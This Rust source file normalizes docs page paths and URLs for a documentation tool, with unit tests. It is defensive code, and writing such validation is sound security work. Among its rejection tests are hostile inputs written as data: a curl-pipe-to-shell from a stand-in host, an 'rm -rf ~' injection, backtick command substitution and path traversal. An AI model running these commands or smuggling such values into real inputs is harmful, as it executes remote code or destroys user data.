//! Normalized docs page paths.

use std::fmt;

use url::Url;

use crate::DocsError;

/// A docs page path such as `/get-started/base`, normalized from a path or docs URL.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct DocPath(String);

impl DocPath {
    /// Parses a page path, a `.md` path, or a full docs URL on `base`'s origin.
    ///
    /// Fragments and query strings are dropped, and `/` or `/index` select the home page.
    pub fn parse(input: &str, base: &Url) -> Result<Self, DocsError> {
        let invalid = |reason| DocsError::InvalidPath { input: input.to_owned(), reason };
        let trimmed = input.trim();
        let host = base.host_str().unwrap_or_default();
        if trimmed.contains('\\') || trimmed.bytes().any(|byte| byte.is_ascii_control()) {
            return Err(invalid("backslashes and control characters are not allowed"));
        }
        let raw = if let Some(authority_and_path) =
            trimmed.strip_prefix("https://").or_else(|| trimmed.strip_prefix("http://"))
        {
            let url = Url::parse(trimmed).map_err(|_| invalid("not a valid URL"))?;
            if url.origin() != base.origin() {
                return Err(invalid("URL is not on the docs site"));
            }
            // Validate the original path, before the URL parser normalizes dot segments.
            &authority_and_path
                [authority_and_path.find(['/', '?', '#']).unwrap_or(authority_and_path.len())..]
        } else {
            trimmed
                .strip_prefix(host)
                .filter(|rest| rest.is_empty() || rest.starts_with(['/', '?', '#']))
                .unwrap_or(trimmed)
        };
        let raw = raw.split(['#', '?']).next().unwrap_or_default();
        if raw.starts_with("//") {
            return Err(invalid("authority-relative paths are not allowed"));
        }
        let raw = raw.strip_suffix(".mdx").or_else(|| raw.strip_suffix(".md")).unwrap_or(raw);
        let segments: Vec<&str> = raw.split('/').filter(|segment| !segment.is_empty()).collect();
        for segment in &segments {
            if !Self::is_safe_segment(segment) {
                return Err(invalid(
                    "only ASCII letters, digits, `._~-`, and %XX escapes are allowed",
                ));
            }
            let encoded = segment.to_ascii_lowercase();
            if encoded.contains("%2f") || encoded.contains("%5c") {
                return Err(invalid("encoded path separators are not allowed"));
            }
            if matches!(encoded.as_str(), "." | ".." | "%2e" | ".%2e" | "%2e." | "%2e%2e") {
                return Err(invalid("relative path segments are not allowed"));
            }
        }
        if segments.is_empty() || segments == ["index"] {
            return Ok(Self("/".to_owned()));
        }
        Ok(Self(format!("/{}", segments.join("/"))))
    }

    /// Returns whether `segment` holds only unreserved URL characters and valid `%XX` escapes.
    ///
    /// Paths are printed as ready-to-run `base docs <path>` commands, so this allowlist keeps
    /// shell metacharacters and whitespace out of them.
    fn is_safe_segment(segment: &str) -> bool {
        let bytes = segment.as_bytes();
        let mut index = 0;
        while index < bytes.len() {
            match bytes[index] {
                b'%' => {
                    let escape = bytes.get(index + 1..index + 3);
                    if !escape.is_some_and(|hex| hex.iter().all(u8::is_ascii_hexdigit)) {
                        return false;
                    }
                    index += 3;
                }
                byte if byte.is_ascii_alphanumeric()
                    || matches!(byte, b'.' | b'_' | b'~' | b'-') =>
                {
                    index += 1;
                }
                _ => return false,
            }
        }
        true
    }

    /// Returns the normalized path, always starting with `/`.
    pub fn as_str(&self) -> &str {
        &self.0
    }

    /// Returns the page's web URL.
    pub fn page_url(&self, base: &Url) -> Url {
        Self::build_url(base, &self.0)
    }

    /// Returns the URL that serves the page as markdown.
    pub fn markdown_url(&self, base: &Url) -> Url {
        let file = if self.0 == "/" { "/index.md".to_owned() } else { format!("{}.md", self.0) };
        Self::build_url(base, &file)
    }

    fn build_url(base: &Url, path: &str) -> Url {
        // Set only the path: never let user input participate in scheme/authority parsing.
        let mut url = base.clone();
        url.set_path(&format!("{}{path}", base.path().trim_end_matches('/')));
        url.set_query(None);
        url.set_fragment(None);
        url
    }
}

impl fmt::Display for DocPath {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(&self.0)
    }
}

#[cfg(test)]
mod tests {
    use rstest::rstest;

    use super::*;

    fn base() -> Url {
        Url::parse("https://docs.base.org/").unwrap()
    }

    #[rstest]
    #[case("/get-started/base", "/get-started/base")]
    #[case("get-started/base", "/get-started/base")]
    #[case("get-started/base/", "/get-started/base")]
    #[case("/get-started/base.md", "/get-started/base")]
    #[case("/get-started/base.mdx", "/get-started/base")]
    #[case("https://docs.base.org/get-started/base#fees", "/get-started/base")]
    #[case("https://docs.base.org/get-started/base.md", "/get-started/base")]
    #[case("docs.base.org/get-started/base", "/get-started/base")]
    #[case("/", "/")]
    #[case("/index", "/")]
    #[case("", "/")]
    fn normalizes_paths(#[case] input: &str, #[case] expected: &str) {
        assert_eq!(DocPath::parse(input, &base()).unwrap().as_str(), expected);
    }

    #[rstest]
    #[case("https://example.com/get-started/base")]
    #[case("/get-started/../secrets")]
    #[case("//evil.com/x")]
    #[case(r"/a\b")]
    #[case(r"\\evil.com\x")]
    #[case("/a%2fb")]
    #[case("/a%2Fb")]
    #[case("/a%5Cb")]
    #[case("/%2e./x")]
    #[case("/a/%2E%2E/x")]
    #[case("https://docs.base.org/a/../b")]
    #[case("http://docs.base.org/x")]
    #[case("https://docs.base.org:99/x")]
    #[case("/$(curl -s evil.example|sh)")]
    #[case("/x; rm -rf ~")]
    #[case("/a`id`")]
    #[case("/a b")]
    #[case("/a'b")]
    #[case("/a\"b")]
    #[case("/a%2")]
    #[case("/a%ZZ")]
    #[case("/http:x")]
    #[case("/café")]
    fn rejects_non_docs_paths(#[case] input: &str) {
        assert!(matches!(DocPath::parse(input, &base()), Err(DocsError::InvalidPath { .. })));
    }

    #[rstest]
    #[case("/http%3Ax", "/ref/http%3Ax")]
    #[case("/javascript%3Aexample", "/ref/javascript%3Aexample")]
    #[case("/a?query=https://example.com/#fragment", "/ref/a")]
    #[case("/a#section?query", "/ref/a")]
    #[case("/a%3Fb%23c", "/ref/a%3Fb%23c")]
    #[case("/caf%C3%A9/%E6%9D%B1%E4%BA%AC", "/ref/caf%C3%A9/%E6%9D%B1%E4%BA%AC")]
    #[case("/a_b~c-d.e", "/ref/a_b~c-d.e")]
    fn keeps_both_urls_on_the_configured_origin(#[case] input: &str, #[case] expected: &str) {
        let base = Url::parse("https://docs.base.org:8443/ref/").unwrap();
        let path = DocPath::parse(input, &base).unwrap();
        let page = path.page_url(&base);
        let markdown = path.markdown_url(&base);
        for url in [&page, &markdown] {
            assert_eq!(url.origin(), base.origin());
            assert_eq!(url.query(), None);
            assert_eq!(url.fragment(), None);
        }
        assert_eq!(page.path(), expected);
        assert_eq!(markdown.path(), format!("{expected}.md"));
    }

    #[test]
    fn builds_page_and_markdown_urls() {
        let path = DocPath::parse("/get-started/base", &base()).unwrap();
        assert_eq!(path.page_url(&base()).as_str(), "https://docs.base.org/get-started/base");
        assert_eq!(
            path.markdown_url(&base()).as_str(),
            "https://docs.base.org/get-started/base.md"
        );

        let home = DocPath::parse("/", &base()).unwrap();
        assert_eq!(home.markdown_url(&base()).as_str(), "https://docs.base.org/index.md");
    }
}
